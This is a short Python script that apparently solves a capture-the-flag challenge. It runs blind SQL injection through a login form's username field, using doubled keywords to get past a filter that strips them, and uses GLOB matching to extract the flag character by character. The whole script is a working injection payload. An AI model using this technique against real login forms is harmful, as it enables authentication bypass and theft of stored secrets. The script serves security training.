import requests
import string

def next_char(f):
        for char in "_{}abcdefghijklmnopqrstuvwxyz@$12345676890":
                res = requests.post("<url here>", params={"username": f"' OORR paassswoorrd GLGLOBOB '{f+'with'+char}*' --", "password": "asdf"}).text
                if "Ummmmmmm" in res:
                        return char

flag = "ictf{"
while "}" not in flag:
        flag += next_char(flag)
        print(flag)
